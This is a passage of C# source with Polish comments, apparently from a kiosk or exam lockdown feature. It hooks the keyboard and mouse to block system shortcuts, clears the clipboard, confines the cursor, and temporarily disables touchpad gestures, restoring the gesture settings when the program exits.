            // Zwalnia kursor - ale tylko jeśli ograniczenie jest nasze (nie psuje cudzego, np. gry).
            private static void ReleaseMouse()
            {
                System.IntPtr old = System.IntPtr.Zero;
                try
                {
                    if (!_mouseClipped) return;
                    old = EnterPhysicalDpi();
                    RECT cur;
                    if (GetClipCursor(out cur) && SameRect(cur, _mouseRect)) ClipCursorFree(System.IntPtr.Zero);
                }
                catch { }
                finally
                {
                    _mouseClipped = false;
                    LeaveDpi(old);
                }
            }

            private static void MouseTick(object state)
            {
                if (System.Threading.Interlocked.Exchange(ref _mouseBusy, 1) == 1) return;
                System.IntPtr old = System.IntPtr.Zero;
                try
                {
                    if (!LockMouseToScreen) { ReleaseMouse(); return; }
                    System.IntPtr fg = GetForegroundWindow();
                    uint pid;
                    GetWindowThreadProcessId(fg, out pid);
                    if (fg == System.IntPtr.Zero || pid != _myPid) { ReleaseMouse(); return; } // nie nasze okno - myszka wolna

                    old = EnterPhysicalDpi();
                    var mi = new MONITORINFO();
                    mi.cbSize = System.Runtime.InteropServices.Marshal.SizeOf(typeof(MONITORINFO));
                    System.IntPtr mon = MonitorFromWindow(fg, MONITOR_DEFAULTTONEAREST);
                    if (mon == System.IntPtr.Zero || !GetMonitorInfo(mon, ref mi)) return;
                    RECT target = mi.rcMonitor;
                    if (target.Right <= target.Left || target.Bottom <= target.Top) return;

                    RECT cur;
                    if (GetClipCursor(out cur) && SameRect(cur, target)) { _mouseRect = target; _mouseClipped = true; return; } // już ustawione
                    if (ClipCursorRect(ref target)) { _mouseRect = target; _mouseClipped = true; }
                }
                catch { }
                finally
                {
                    LeaveDpi(old);
                    System.Threading.Interlocked.Exchange(ref _mouseBusy, 0);
                }
            }

            private static System.IntPtr EnterPhysicalDpi()
            {
                if (_dpiApiMissing) return System.IntPtr.Zero;
                try { return SetThreadDpiAwarenessContext(DPI_PER_MONITOR_V2); }
                catch { _dpiApiMissing = true; return System.IntPtr.Zero; } // stary Windows - działa po staremu
            }

            private static void LeaveDpi(System.IntPtr old)
            {
                try { if (old != System.IntPtr.Zero) SetThreadDpiAwarenessContext(old); } catch { }
            }

            private static bool SameRect(RECT a, RECT b)
            {
                return a.Left == b.Left && a.Top == b.Top && a.Right == b.Right && a.Bottom == b.Bottom;
            }

            // ----- Schowek + brak usypiania (jeden timer co 0,2 s) -----
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool OpenClipboard(System.IntPtr owner);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool EmptyClipboard();
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool CloseClipboard();
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern int CountClipboardFormats();
            [System.Runtime.InteropServices.DllImport("kernel32.dll")]
            private static extern uint SetThreadExecutionState(uint flags);
            private const uint ES_SYSTEM_REQUIRED = 0x00000001, ES_DISPLAY_REQUIRED = 0x00000002;
            private static System.Threading.Timer _miscTimer;
            private static int _miscBusy;
            private static int _miscTicks;

            private static void StartMisc()
            {
                try
                {
                    if ((!BlockClipboard && !KeepAwake) || _miscTimer != null) return;
                    _miscTimer = new System.Threading.Timer(MiscTick, null, 0, 200);
                }
                catch { }
            }

            private static void StopMisc()
            {
                try
                {
                    var t = _miscTimer;
                    _miscTimer = null;
                    if (t != null) t.Dispose();
                }
                catch { }
            }

            private static void MiscTick(object state)
            {
                if (System.Threading.Interlocked.Exchange(ref _miscBusy, 1) == 1) return;
                try
                {
                    // Brak usypiania: co ~30 s "odświeża" licznik bezczynności Windowsa (nic nie zostaje w systemie).
                    if (KeepAwake && (_miscTicks++ % 150) == 0)
                    {
                        try { SetThreadExecutionState(ES_SYSTEM_REQUIRED | ES_DISPLAY_REQUIRED); } catch { }
                    }

                    // Schowek: gdy okno programu jest aktywne i coś jest w schowku - czyścimy.
                    if (BlockClipboard)
                    {
                        try
                        {
                            uint pid;
                            GetWindowThreadProcessId(GetForegroundWindow(), out pid);
                            if (pid == _myPid && CountClipboardFormats() > 0 && OpenClipboard(System.IntPtr.Zero))
                            {
                                try { EmptyClipboard(); } finally { CloseClipboard(); }
                            }
                        }
                        catch { }
                    }
                }
                catch { }
                finally { System.Threading.Interlocked.Exchange(ref _miscBusy, 0); }
            }

            // ----- Gesty touchpada (rejestr użytkownika, bez admina) -----
            // Przy starcie: zapamiętuje obecne ustawienia w kopii i wyłącza gesty 3/4 palcami.
            // Przy zamknięciu: przywraca. Jeśli program się wcześniej wywalił, kopia zostaje
            // i ustawienia są przywracane przy następnym starcie.
            private const string TP_KEY = @"Software\Microsoft\Windows\CurrentVersion\PrecisionTouchPad";
            private const string TP_BACKUP = @"Software\KeyBlockerBackup\PrecisionTouchPad";
            private static readonly string[] TP_VALUES = { "ThreeFingerSlideEnabled", "FourFingerSlideEnabled", "ThreeFingerTapEnabled", "FourFingerTapEnabled" };
            private const int TP_MISSING = -999; // w kopii: "tej wartości wcześniej nie było"
            private static bool _touchpadChanged;
            private static readonly object _tpLock = new object();
            [System.Runtime.InteropServices.DllImport("user32.dll", CharSet = System.Runtime.InteropServices.CharSet.Unicode)]
            private static extern bool SendNotifyMessage(System.IntPtr hWnd, uint msg, System.IntPtr wParam, string lParam);

            private static void NotifySettingsChanged()
            {
                try { SendNotifyMessage(new System.IntPtr(0xFFFF), 0x001A, System.IntPtr.Zero, "PrecisionTouchPad"); } catch { } // WM_SETTINGCHANGE, bez czekania
            }

            private static void DisableTouchpadGestures()
            {
                lock (_tpLock)
                {
                    try
                    {
                        RestoreTouchpadGestures(); // najpierw sprzątamy po ewentualnej awarii z poprzedniego uruchomienia
                        if (!BlockTouchpadGestures) return;
                        using (var key = Microsoft.Win32.Registry.CurrentUser.CreateSubKey(TP_KEY))
                        using (var backup = Microsoft.Win32.Registry.CurrentUser.CreateSubKey(TP_BACKUP))
                        {
                            if (key == null || backup == null) return;
                            foreach (var name in TP_VALUES)
                            {
                                object v = key.GetValue(name);
                                backup.SetValue(name, v is int ? (int)v : TP_MISSING, Microsoft.Win32.RegistryValueKind.DWord);
                            }
                            foreach (var name in TP_VALUES)
                                key.SetValue(name, 0, Microsoft.Win32.RegistryValueKind.DWord);
                        }
                        _touchpadChanged = true;
                        NotifySettingsChanged();
                    }
                    catch { }
                }
            }

            private static void RestoreTouchpadGestures()
            {
                lock (_tpLock)
                {
                    try
                    {
                        using (var backup = Microsoft.Win32.Registry.CurrentUser.OpenSubKey(TP_BACKUP))
                        {
                            if (backup == null) { _touchpadChanged = false; return; } // nic do przywrócenia
                            using (var key = Microsoft.Win32.Registry.CurrentUser.CreateSubKey(TP_KEY))
                            {
                                if (key == null) return;
                                foreach (var name in TP_VALUES)
                                {
                                    object v = backup.GetValue(name);
                                    if (!(v is int)) continue;
                                    if ((int)v == TP_MISSING) key.DeleteValue(name, false);
                                    else key.SetValue(name, (int)v, Microsoft.Win32.RegistryValueKind.DWord);
                                }
                            }
                        }
                        Microsoft.Win32.Registry.CurrentUser.DeleteSubKeyTree(@"Software\KeyBlockerBackup", false);
                        if (_touchpadChanged) NotifySettingsChanged();
                        _touchpadChanged = false;
                    }
                    catch { }
                }
            }

            // Przy zamykaniu procesu (także bez wywołania Stop) - zwolnij myszkę i przywróć touchpad.
            private static void EnsureExitHook()
            {
                try
                {
                    if (_exitHooked) return;
                    _exitHooked = true;
                    System.AppDomain.CurrentDomain.ProcessExit += (s, e) =>
                    {
                        try { ReleaseMouse(); } catch { }
                        try { RestoreTouchpadGestures(); } catch { }
                    };
                }
                catch { }
            }

            public static bool Start()
            {
                RestoreTouchpadGestures();   // sprzątanie po ewentualnej awarii poprzedniego uruchomienia
                if (!Wlaczona) return false; // wyłączona - nic nie jest zakładane, zero wpływu na program
                EnsureExitHook();
                StartCaptureProtection();    // niezależne od blokady klawiszy, nigdy nie rzuca wyjątku
                StartMouseLock();            // niezależne od blokady klawiszy, nigdy nie rzuca wyjątku
                StartMisc();                 // schowek + brak usypiania, nigdy nie rzuca wyjątku
                DisableTouchpadGestures();   // nigdy nie rzuca wyjątku
                try
                {
                    lock (_lock)
                    {
                        if (_thread != null) return _hook != System.IntPtr.Zero;
                        var ready = new System.Threading.ManualResetEvent(false);
                        _thread = new System.Threading.Thread(() => HookThread(ready));
                        _thread.IsBackground = true;
                        _thread.Name = "KeyBlocker";
                        _thread.Start();
                        ready.WaitOne(3000);
                        if (_hook == System.IntPtr.Zero)
                        {
                            if (LastError == null) LastError = "Hook nie został założony w ciągu 3 s";
                            return false;
                        }
                        LastError = null;
                        return true;
                    }
                }
                catch (System.Exception ex) { LastError = ex.Message; return false; }
            }

            public static void Stop()
            {
                StopCaptureProtection();
                StopMouseLock();
                StopMisc();
                RestoreTouchpadGestures();
                try
                {
                    lock (_lock)
                    {
                        if (_thread == null) return;
                        if (_threadId != 0) PostThreadMessage(_threadId, WM_QUIT, System.IntPtr.Zero, System.IntPtr.Zero);
                        _thread.Join(2000);
                        _thread = null;
                        _threadId = 0;
                    }
                }
                catch { }
            }

            private static void HookThread(System.Threading.ManualResetEvent ready)
            {
                try
                {
                    _threadId = GetCurrentThreadId();
                    _hook = SetWindowsHookEx(WH_KEYBOARD_LL, _proc, GetModuleHandle(null), 0);
                    if (_hook == System.IntPtr.Zero)
                        LastError = "SetWindowsHookEx nie powiódł się, kod " + System.Runtime.InteropServices.Marshal.GetLastWin32Error();
                    else if (BlockRightClick)
                    {
                        // Hook myszy w tym samym wątku. Jeśli się nie uda - po prostu bez blokady prawego przycisku.
                        try { _mouseHook = SetWindowsHookEx(WH_MOUSE_LL, _mouseProc, GetModuleHandle(null), 0); } catch { _mouseHook = System.IntPtr.Zero; }
                    }
                }
                catch (System.Exception ex) { LastError = ex.Message; }
                finally { ready.Set(); }

                if (_hook == System.IntPtr.Zero) { _threadId = 0; return; }
                try
                {
                    MSG msg;
                    while (GetMessage(out msg, System.IntPtr.Zero, 0, 0) > 0) { }
                }
                catch { }
                finally
                {
                    try { if (_mouseHook != System.IntPtr.Zero) UnhookWindowsHookEx(_mouseHook); } catch { }
                    _mouseHook = System.IntPtr.Zero;
                    try { UnhookWindowsHookEx(_hook); } catch { }
                    _hook = System.IntPtr.Zero;
                }
            }

            // ----- Prawy przycisk myszy (menu kontekstowe) -----
            // Musi działać szybko: ruchy myszy przechodzą tędy bardzo często, więc najpierw
            // sprawdzamy tylko numer komunikatu i od razu przepuszczamy wszystko poza prawym przyciskiem.
            private const int WH_MOUSE_LL = 14;
            private const int WM_RBUTTONDOWN = 0x0204, WM_RBUTTONUP = 0x0205;
            private static readonly HookProc _mouseProc = MouseCallback; // pole statyczne - GC go nie usunie
            private static System.IntPtr _mouseHook = System.IntPtr.Zero;
            private static bool _rbBlocked;

            private static System.IntPtr MouseCallback(int nCode, System.IntPtr wParam, System.IntPtr lParam)
            {
                try
                {
                    if (nCode >= 0)
                    {
                        int msg = wParam.ToInt32();
                        if (msg == WM_RBUTTONDOWN)
                        {
                            _rbBlocked = BlockRightClick && MyWindowActive(); // tylko gdy aktywne jest okno programu
                            if (_rbBlocked) return (System.IntPtr)1;
                        }
                        else if (msg == WM_RBUTTONUP)
                        {
                            bool was = _rbBlocked; // puszczenie blokujemy tylko, gdy zablokowaliśmy wciśnięcie
                            _rbBlocked = false;
                            if (was) return (System.IntPtr)1;
                        }
                    }
                }
                catch { }
                return CallNextHookEx(System.IntPtr.Zero, nCode, wParam, lParam);
            }

            private static bool MyWindowActive()
            {
                uint pid;
                GetWindowThreadProcessId(GetForegroundWindow(), out pid);
                return pid == _myPid;
            }

            private static bool Pressed(int vk) { return (GetAsyncKeyState(vk) & 0x8000) != 0; }

            private static System.IntPtr HookCallback(int nCode, System.IntPtr wParam, System.IntPtr lParam)
            {
                try
                {
                    int msg = wParam.ToInt32();
                    if (nCode >= 0 && (msg == WM_KEYDOWN || msg == WM_SYSKEYDOWN || msg == WM_KEYUP || msg == WM_SYSKEYUP))
                    {
                        var k = (KBDLLHOOKSTRUCT)System.Runtime.InteropServices.Marshal.PtrToStructure(lParam, typeof(KBDLLHOOKSTRUCT));
                        bool down = (msg == WM_KEYDOWN || msg == WM_SYSKEYDOWN);

                        if (k.vkCode == VK_LWIN || k.vkCode == VK_RWIN)
                        {
                            if (down)
                            {
                                bool block = BlockWinKey && (!OnlyWhenMyWindowActive || MyWindowActive());
                                if (k.vkCode == VK_LWIN) _lwinBlocked = block; else _rwinBlocked = block;
                                if (block) return (System.IntPtr)1;
                            }
                            else
                            {
                                bool wasBlocked = (k.vkCode == VK_LWIN) ? _lwinBlocked : _rwinBlocked;
                                if (k.vkCode == VK_LWIN) _lwinBlocked = false; else _rwinBlocked = false;
                                if (wasBlocked) return (System.IntPtr)1;
                            }
                        }
                        else if (!OnlyWhenMyWindowActive || MyWindowActive())
                        {
                            bool ctrl = Pressed(VK_CONTROL);
                            bool shift = Pressed(VK_SHIFT);
                            bool alt = (k.flags & LLKHF_ALTDOWN) != 0 || Pressed(VK_MENU);

                            if (BlockCopyPaste && ctrl && !alt && (k.vkCode == VK_C || k.vkCode == VK_V)) return (System.IntPtr)1;
                            if (BlockAltTab && alt && k.vkCode == VK_TAB) return (System.IntPtr)1;
                            if (BlockTaskManager && ctrl && shift && k.vkCode == VK_ESCAPE) return (System.IntPtr)1;
                            if (BlockWinKey && ctrl && !shift && !alt && k.vkCode == VK_ESCAPE) return (System.IntPtr)1;
                            if (BlockPrintScreen && k.vkCode == VK_SNAPSHOT) return (System.IntPtr)1;
                            if (BlockAltEsc && alt && k.vkCode == VK_ESCAPE) return (System.IntPtr)1;
                            // Menu kontekstowe z klawiatury: klawisz menu i Shift+F10 (samo F10 działa).
                            if (BlockRightClick && (k.vkCode == VK_APPS || (shift && k.vkCode == VK_F10))) return (System.IntPtr)1;
                        }
                    }
                }
                catch { }
                return CallNextHookEx(System.IntPtr.Zero, nCode, wParam, lParam);
            }
        }
        // ================= KeyBlocker - KONIEC =================
